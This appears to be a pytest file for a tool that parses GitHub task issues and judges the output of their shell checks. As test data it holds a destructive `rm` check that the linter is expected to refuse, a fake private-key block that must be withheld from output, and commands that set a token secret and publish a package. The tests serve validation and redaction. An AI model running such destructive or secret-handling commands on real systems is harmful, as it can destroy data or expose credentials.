def test_session_field_is_parsed_and_absent_means_empty():
    from openloops.obligations import parse_session

    assert parse_session("**Ask:** x\n\n**Session:** abc-123\n") == "abc-123"
    assert parse_session("Session: `abc`") == "abc"
    assert parse_session("```\n**Session:** quoted\n```") == ""
    assert parse_session("**Verify:** `true`") == ""


def test_an_issue_with_a_command_is_owed_with_its_run_line_first():
    body = "**Ask:** publish\n\n**Verify:** `test -f x`\n\n```bash\nnpm publish\n```\n"
    row = only([issue(7, body=body)])
    assert row["run"] == "cd ~ && ol runbook-issue acme/widget#7"
    assert only([issue(predicate="test -f x")])["run"] == ""


CRLF_BODY = "**Ask:** set it\r\n\r\n```bash\r\ngh secret set PYPI_TOKEN -R o/r\r\n```\r\n**Verify:** `test -f x`\r\n"


def test_a_crlf_body_gives_the_same_command_everywhere():
    from openloops import runbook_issue as ri
    from openloops import tasks
    from openloops.obligations import command_blocks, is_runnable, parse_verify

    assert command_blocks(CRLF_BODY) == ["gh secret set PYPI_TOKEN -R o/r"]
    assert tasks._first_command(CRLF_BODY) == "gh secret set PYPI_TOKEN -R o/r"
    assert is_runnable(CRLF_BODY)
    assert parse_verify(CRLF_BODY)[0] == "test -f x"
    plan = ri.plan_from_issue(
        {"ref": "o/r#1", "body": CRLF_BODY, "title": "t"}, keep_open=None
    )
    assert plan.steps[0].command == "gh secret set PYPI_TOKEN -R o/r"


def test_a_row_says_whether_it_was_attempted_and_what_its_blocks_line_names():
    body = "**Ask:** x\n**Blocks:** acme/w#3, #4\n"
    row = only([{**issue(7, body=body), "labels": [{"name": "attempted"}]}])
    assert row["attempted"] is True
    assert set(row["blocks"]) == {"acme/w#3", "acme/widget#4"}
    plain = only([issue(8)])
    assert plain["attempted"] is False and not plain["blocks"]


def test_the_owed_text_shows_attempted_and_blocks(monkeypatch, capsys):
    from openloops.__main__ import _owed_report

    base = {"state": "open", "repo": "a/b", "number": 1, "title": "t", "age_days": 1,
            "predicate": "", "evidence": "", "attempted": True, "blocks": ["a/b#2"]}  # fmt: skip
    text = _owed_report({"listed": True, "checked": True, "truncated": False,
                         "counts": {"open": 1, "discharged": 0, "unknown": 0, "total": 1, "with_predicate": 0},
                         "rows": [base], "owners": [], "label": "manual-task", "error": ""})  # fmt: skip
    assert "[attempted, blocks 1]" in text


def test_lint_lists_a_task_with_no_verify_a_refused_verify_or_labels_that_disagree():
    ok = {"number": 1, "repository": {"nameWithOwner": "a/b"}, "url": "u",
          "body": "**Run it:** `cd ~ && ol runbook-issue a/b#1`\n**Ask:** x\n**Verify:** `test -f x`",
          "labels": [{"name": "manual-task"}]}  # fmt: skip
    no_verify = {**ok, "number": 2, "body": "**Ask:** x"}
    refused = {**ok, "number": 3, "body": "**Ask:** x\n**Verify:** `rm x`"}
    wrong = {
        **ok,
        "number": 4,
        "body": ok["body"].replace("a/b#1", "a/b#4"),
        "labels": [{"name": "manual-task"}, {"name": "irreversible"}],
    }
    from openloops.obligations import lint_issues

    out = lint_issues(owners=["a"], issues_source=[ok, no_verify, refused, wrong])
    by = {r["ref"]: r["problems"] for r in out["rows"]}
    assert out["listed"] and out["checked"] == 4 and "a/b#1" not in by
    assert by["a/b#2"] == ["no **Verify:** field"]
    assert "refused as a check" in by["a/b#3"][0]
    assert "irreversible" in by["a/b#4"][0]

    def broken(**q):
        raise GhUnavailable("no gh")

    assert lint_issues(owners=["a"], issues_source=broken)["listed"] is False


def test_a_row_carries_what_a_spoken_answer_needs():
    body = (
        "**Ask:** Keep the old name or switch to quill?\n"
        "**Recommendation:** switch to quill\n"
        "**Default if no answer:** keep the old name\n"
        "**Verify:** `true`\n"
    )
    row = only([issue(body=body)])
    assert (row["ask"], row["recommendation"], row["default"]) == (
        "Keep the old name or switch to quill?",
        "switch to quill",
        "keep the old name",
    )
    assert "do/decide" in row["task_labels"] and row["by_ear"] is True


def test_a_row_carries_the_day_a_task_is_due():
    from openloops.__main__ import _owed_report

    due = issue(body="**Ask:** Sign it.\n**Due:** 2027-01-15\n**Verify:** `true`\n")
    report = tools.owed(owners=["acme"], issues_source=[due], run_predicate=lambda c: 1)
    (row,) = report["rows"]
    assert row["due"] == "2027-01-15" and row["predicate"] == "true"
    assert "[due 2027-01-15]" in _owed_report(report)
    plain = only([issue(body="**Ask:** Sign it by 2027-01-15.\n")])
    assert plain["due"] == ""


def test_a_task_with_a_command_or_no_recommendation_is_not_by_ear():
    run = only(
        [issue(body="**Ask:** Run it.\n**Recommendation:** yes\n\n```bash\nls\n```\n")]
    )
    bare = only([issue(body="**Ask:** Which one?\n**Options:**\n- a\n- b\n")])
    assert run["by_ear"] is False and bare["by_ear"] is False
    assert bare["recommendation"] == "" and bare["default"] == ""


def test_spoken_fields_stop_before_the_folded_detail_and_a_link_is_not_by_ear():
    body = (
        "**Ask:** Say yes to all three; the plan page https://pages.example/plan has the detail.\n"
        "**Recommendation:** yes to all three\n"
        "**Default if no answer:** nothing is published\n"
        "<details><summary>What I found</summary>\nlong notes\n</details>\n"
    )
    row = only([issue(body=body)])
    assert row["default"] == "nothing is published" and "<details" not in row["default"]
    assert row["recommendation"] == "yes to all three" and row["by_ear"] is False


def test_an_ask_that_sends_you_to_look_first_is_not_by_ear():
    look = only(
        [
            issue(
                body="**Ask:** Check on an iPhone that it plays.\n**Recommendation:** yes\n"
            )
        ]
    )
    plain = only(
        [
            issue(
                body="**Ask:** **Keep** the old name?\n**Recommendation:** **keep** it\n"
            )
        ]
    )
    assert look["by_ear"] is False
    assert plain["by_ear"] is True and plain["recommendation"] == "keep it"


def test_with_no_ask_line_the_title_decides_whether_it_is_by_ear():
    row = only(
        [
            issue(
                title="Check on an iPhone that sign-in holds",
                body="**Recommendation:** yes\n",
            )
        ]
    )
    assert row["ask"] == "" and row["by_ear"] is False


#: What a check printed, and whether that is an answer: judged on all it printed, not on
#: the one short line kept for display.
_TRACEBACK = (
    "Traceback (most recent call last):\n"
    '  File "<string>", line 1, in <module>\n'
    "ModuleNotFoundError: No module named 'pkg'"
)


@pytest.mark.skipif(sys.platform == "win32", reason="cat reads the sample")
@pytest.mark.parametrize(
    "printed, state",
    [
        (_TRACEBACK, "unknown"),
        ("a line of the log\n" * 60 + "HTTP 401: Bad credentials", "unknown"),
        (_TRACEBACK + "\n1 of 3 left to do", "open"),
        ("a line of the log\n" * 60 + "still 2 to do", "open"),
        # a log or a listing that mentions an error on its way has still answered
        ("a line\n" * 90 + "retry: connection refused\n" + "x\n" * 9 + "2 to do", "open"),
    ],
)
def test_a_check_is_judged_by_where_its_error_is(tmp_path, printed, state):
    sample = tmp_path / "printed.txt"
    sample.write_text(printed + "\n")
    issue = {
        "repository": {"nameWithOwner": "acme/widget"},
        "number": 1,
        "title": "t",
        "body": f"**Verify:** `cat {sample} >&2; exit 1`",
        "createdAt": "2026-12-01T00:00:00Z",
    }
    report = owed(
        owners=["acme"], issues_source=[issue], write_guard=lambda command: ""
    )
    (row,) = report["rows"]
    assert row["state"] == state, row["evidence"]
    assert "\n" not in row["evidence"] and len(row["evidence"]) < 520
    if "401" in printed:
        assert "HTTP 401" in row["evidence"]  # why it is unknown, not the log's start


def test_a_listing_on_stdout_is_an_answer_whatever_its_last_line_says():
    listing = "a line of the listing\n" * 60 + "404 not found.html differs"
    assert not_an_answer(1, listing, stderr="") == ""
    assert not_an_answer(1, listing + "\nHTTP 401", stderr="HTTP 401") != ""


def _said(tmp_path, *, stderr, status=1):
    source = tmp_path / "err.txt"
    source.write_text(stderr, encoding="utf-8")
    return shell_predicate(f"cat '{source.as_posix()}' >&2; exit {status}")


@pytest.mark.skipif(os.name == "nt", reason="the check is a POSIX shell line")
@pytest.mark.parametrize("status", [1, 127])
def test_a_key_printed_by_a_check_that_failed_is_withheld_whole(tmp_path, status):
    """The lines to show are picked after the withholding: a cut key is not recognised."""
    dashes = "-" * 5
    key = [f"{dashes}BEGIN OPENSSH PRIVATE KEY{dashes}", *["b3BlbnNzaC1rZXktdjEA" * 3] * 8,
           f"{dashes}END OPENSSH PRIVATE KEY{dashes}"]  # fmt: skip
    outcome = _said(
        tmp_path, stderr="\n".join(["permission denied", *key]) + "\n", status=status
    )
    assert outcome.unusable
    assert "withheld" in outcome.output
    assert "b3Blbn" not in outcome.output and "PRIVATE KEY" not in outcome.output


@pytest.mark.skipif(os.name == "nt", reason="the check is a POSIX shell line")
def test_the_line_that_says_why_a_check_failed_comes_first(tmp_path):
    hints = "\n".join(f"hint {n}" for n in range(3))
    out = _said(tmp_path, stderr=f"checking\nHTTP 401: Bad credentials\n{hints}\n")
    assert out.unusable and out.output.startswith("HTTP 401: Bad credentials")


@pytest.mark.skipif(os.name == "nt", reason="the check is a POSIX shell line")
def test_the_line_shown_is_the_error_not_a_file_that_is_named_like_one(tmp_path):
    source = tmp_path / "err.txt"
    source.write_text("HTTP 401: Bad credentials\nhint\n", encoding="utf-8")
    listing = "404 not found.html " + "x" * 500
    said = shell_predicate(f"echo '{listing}'; cat '{source.as_posix()}' >&2; exit 1")
    assert said.output.startswith("HTTP 401: Bad credentials")


def test_a_module_python_cannot_find_is_no_answer():
    assert not_an_answer(1, "/usr/bin/python3: No module named nosuchpkg")
    assert not not_an_answer(1, "the log says: No module named x, 2 to do")
